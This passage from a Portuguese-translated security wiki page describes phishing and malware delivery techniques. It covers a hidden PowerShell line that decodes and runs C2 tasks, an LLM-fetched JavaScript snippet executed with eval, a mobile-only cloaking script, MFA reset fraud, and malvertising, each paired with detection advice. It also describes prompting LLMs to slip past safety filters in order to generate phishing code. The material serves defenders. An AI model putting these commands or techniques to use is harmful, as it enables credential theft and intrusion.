  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * Isso preserva a flexibilidade do C2 (o servidor pode trocar as tarefas sem atualizar a DLL) e oculta as janelas do console. Procure processos filhos do PowerShell iniciados por `rundll32.exe` que usem em conjunto `-WindowStyle Hidden` + `FromBase64String` + `Invoke-Expression`.
* Os defensores podem procurar callbacks HTTP(S) no formato `...page.php?tynor=<COMPUTER>sss<USER>` e intervalos de consulta de 5 minutos após o carregamento da DLL.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>Malvertising acionado pela exibição por meio de RTB

Ao contrário de um resultado de pesquisa patrocinado, que exige um clique, um anúncio RTB pode carregar JavaScript de terceiros quando sua peça publicitária é renderizada em um site ou aplicativo. O Citizen Lab observou tags de anúncio chamando um servidor de decisão separado com identificadores de publicidade. A maioria das impressões recebeu uma resposta vazia; impressões selecionadas podiam receber JavaScript. Uma resposta benigna durante a reprodução, portanto, não comprova que todos os espectadores receberam o mesmo conteúdo.<sup>[[14]](#references)</sup>

Este é um **mecanismo de entrega**, não uma exploração por si só: executar JavaScript num contexto de renderização de anúncios não instala spyware automaticamente. A exploração subjacente do navegador ou do sistema operativo não foi divulgada, portanto, uma impressão de anúncio ou um pedido ao servidor de decisão, por si só, não constitui prova de infeção. Para saber mais sobre a ligação de identificadores na segmentação por RTB, consulte [Modelagem de ameaças e separação de identidades](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>Operações de phishing aprimoradas por IA
Os atacantes agora combinam **APIs de LLM e clonagem de voz** para criar iscas totalmente personalizadas e interagir em tempo real.

| Camada | Exemplo de uso por um agente de ameaça |
|-------|-----------------------------|
|Automação|Gerar e enviar mais de 100 mil e-mails/SMS com redação e links de rastreamento aleatorizados.|
|IA generativa|Produzir e-mails *únicos* , com referências a fusões e aquisições públicas e piadas internas das redes sociais; usar a voz falsa do CEO numa fraude de retorno de chamada.|
|IA agêntica|Registar domínios e recolher informações de fontes abertas de forma autónoma, além de criar e-mails para a etapa seguinte quando uma vítima clica, mas não envia as credenciais.|

**Defesa:**  
• Adicione **banners dinâmicos** que assinalem mensagens enviadas por automação não fiável (através de anomalias de ARC/DKIM).  
• Implemente **frases de desafio biométrico de voz** para pedidos telefónicos de alto risco.  
• Simule continuamente iscas geradas por IA nos programas de consciencialização — os modelos estáticos estão obsoletos.

Veja também — abuso da navegação agêntica para phishing de credenciais:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Veja também — abuso de ferramentas CLI locais e MCP por agentes de IA (para inventário de segredos e deteção):

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>Montagem de JavaScript de phishing em tempo de execução assistida por LLM (geração de código no navegador)

Os atacantes podem distribuir HTML aparentemente benigno e **gerar o código de roubo em tempo de execução** ao pedir JavaScript a uma **API de LLM fiável** e, em seguida, executá-lo no navegador (por exemplo, `eval` ou `<script>`).<sup>[[8]](#references)</sup>

1. **Prompt como ofuscação:** codifique URLs de exfiltração e strings Base64 no prompt; ajuste a redação para contornar filtros de segurança e reduzir alucinações.
2. **Chamada de API do lado do cliente:** ao carregar, o JS chama um LLM público (Gemini/DeepSeek/etc.) ou um proxy CDN; apenas o prompt/a chamada à API está presente no HTML estático.
3. **Montar e executar:** concatene a resposta e execute-a (polimórfica a cada visita):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Phishing/exfiltração:** o código gerado personaliza a isca (por exemplo, análise de token do LogoKit) e envia credenciais para o endpoint oculto no prompt.

**Características de evasão**
- O tráfego chega a domínios conhecidos de LLMs ou a proxies de CDN confiáveis; às vezes, por WebSockets até um backend.
- Não há payload estático; o JavaScript malicioso só existe após a renderização.
- As gerações não determinísticas produzem ladrões de dados **únicos** por sessão.

**Ideias de detecção**
- Execute sandboxes com JavaScript habilitado; sinalize **`eval` em tempo de execução/criação dinâmica de scripts originados de respostas de LLM**.
- Procure solicitações POST do front-end para APIs de LLM seguidas imediatamente por `eval`/`Function` no texto retornado.
- Gere alertas para domínios de LLM não autorizados no tráfego do cliente, seguidos por envios POST de credenciais.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>Fadiga de MFA / variante de bombardeio de notificações push — redefinição forçada
Além do bombardeio clássico de notificações push, os operadores simplesmente **forçam um novo cadastro de MFA** durante a ligação com o suporte técnico, invalidando o token existente do usuário. Qualquer solicitação de login subsequente parece legítima para a vítima.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

Monitore eventos do AzureAD/AWS/Okta em que **`deleteMFA` + `addMFA`** ocorram **em poucos minutos a partir do mesmo IP**.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>Sequestro da área de transferência / Pastejacking

Os invasores podem copiar silenciosamente comandos maliciosos para a área de transferência da vítima a partir de uma página comprometida ou com typosquatting e, em seguida, induzir o usuário a colá-los em **Win + R**, **Win + X** ou em uma janela de terminal, executando código arbitrário sem qualquer download ou anexo.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Phishing móvel e distribuição de aplicativos maliciosos (Android e iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>Sequestro do vínculo de dispositivo do WhatsApp por engenharia social com QR code
* Uma página-isca (por exemplo, um “canal” falso de ministério/CERT) exibe um QR code do WhatsApp Web/Desktop e instrui a vítima a escaneá-lo, adicionando silenciosamente o invasor como **dispositivo vinculado**.<sup>[[12]](#references)</sup>
* O invasor obtém imediatamente visibilidade das conversas e dos contatos até que a sessão seja removida. Mais tarde, as vítimas podem ver uma notificação de “novo dispositivo vinculado”; os defensores podem procurar eventos inesperados de vinculação de dispositivos ocorridos pouco depois de visitas a páginas de QR code não confiáveis.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Phishing restrito a dispositivos móveis para escapar de rastreadores e sandboxes
Os operadores cada vez mais restringem seus fluxos de phishing por meio de uma simples verificação do dispositivo, para que os rastreadores de desktop nunca cheguem às páginas finais. Um padrão comum é um pequeno script que verifica se o DOM aceita toque e envia o resultado para um endpoint do servidor; clientes que não são móveis recebem HTTP 500 (ou uma página em branco), enquanto usuários de dispositivos móveis recebem o fluxo completo.<sup>[[7]](#references)</sup>

Trecho mínimo do cliente (lógica típica):

```html
<script src="/static/detect_device.js"></script>
```

Lógica de `detect_device.js` (simplificada):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Comportamento do servidor observado com frequência:
- Define um cookie de sessão durante o primeiro carregamento.
- Aceita `POST /detect {"is_mobile":true|false}`.
- Retorna 500 (ou um marcador provisório) para solicitações GET subsequentes quando `is_mobile=false`; exibe conteúdo de phishing somente se `true`.

Heurísticas de investigação e detecção:
- Consulta do urlscan: `filename:"detect_device.js" AND page.status:500`
- Telemetria da Web: sequência `GET /static/detect_device.js` → `POST /detect` → HTTP 500 para dispositivos não móveis; os caminhos legítimos para vítimas em dispositivos móveis retornam 200, seguido de HTML/JS.
- Bloqueie ou examine minuciosamente páginas que condicionam o conteúdo exclusivamente a `ontouchstart` ou a verificações semelhantes do dispositivo.

Dicas de defesa:
- Execute rastreadores com características semelhantes às de dispositivos móveis e JavaScript ativado para revelar conteúdo restrito.
- Gere alertas para respostas 500 suspeitas após `POST /detect` em domínios recém-registrados.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>Verificações de câmera controladas pelo servidor em entrevistas falsas

Um portal de entrevistas falso pode apresentar uma falha na câmera como motivo para instalar um suposto driver. Em um portal, o botão Iniciar lia o `driverStatus` fornecido pelo servidor da conta **antes** de chamar `navigator.mediaDevices.getUserMedia()`. Quando o status era zero, ele ignorava a solicitação da câmera, exibia um estado de verificação por seis segundos e, em seguida, mostrava um erro de compatibilidade. A solicitação real da câmera era reservada para contas marcadas como tendo instalado o driver. O vídeo era opcional, portanto a falha era uma isca, não um pré-requisito técnico.<sup>[[15]](#references)</sup>

O erro direcionava os candidatos para uma página de “configuração recomendada do VS Code”. Essa página selecionava um download específico para a plataforma com base no agente do usuário do navegador e instruía o candidato a executá-lo localmente; o instalador baixado buscava e executava um carregador Node. Abrir apenas a página da câmera não o executava. O mesmo processo de contratação também oferecia um projeto para fazer em casa com um acionador separado de [acionador de plugin Tailwind em tempo de compilação](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Geração de variações de domínio usadas em phishing (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Como encontrar phishing: ferramentas e técnicas (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [Roubo de credenciais e bypass da 2FA usando noVNC (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [Roubo de sessões e contorno da 2FA com EvilnoVNC (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Como instalar e configurar o DKIM com Postfix no Debian Wheezy (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [Relatório global de resposta a incidentes Unit 42 de 2025 – edição sobre engenharia social](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Smishing silencioso – infraestrutura de phishing direcionada a dispositivos móveis e heurísticas (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [A nova fronteira dos ataques de montagem em tempo de execução: usando LLMs para gerar JavaScript de phishing em tempo real](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Falsificação de identidade, sequestro de cliques e TDS: por dentro de um ecossistema de distribuição de malware](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Bitsquatting do Windows.com (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Sequestro do tráfego para o windows.com da Microsoft com inversão de bits (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [Amor? Na verdade: aplicativo de namoro falso usado como isca em campanha direcionada de spyware no Paquistão](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [IoCs e amostras do ESET GhostChat](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [Expondo o AdFection: como a Discover-Tech transformou anúncios direcionados em um canal para spyware mercenário sem necessidade de interação](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [Pesquisa de Segurança da JFrog - Entrevista Contagiosa - A Uma Entrevista de uma Infecção](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point Research - Nem tudo que reluz é ouro](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
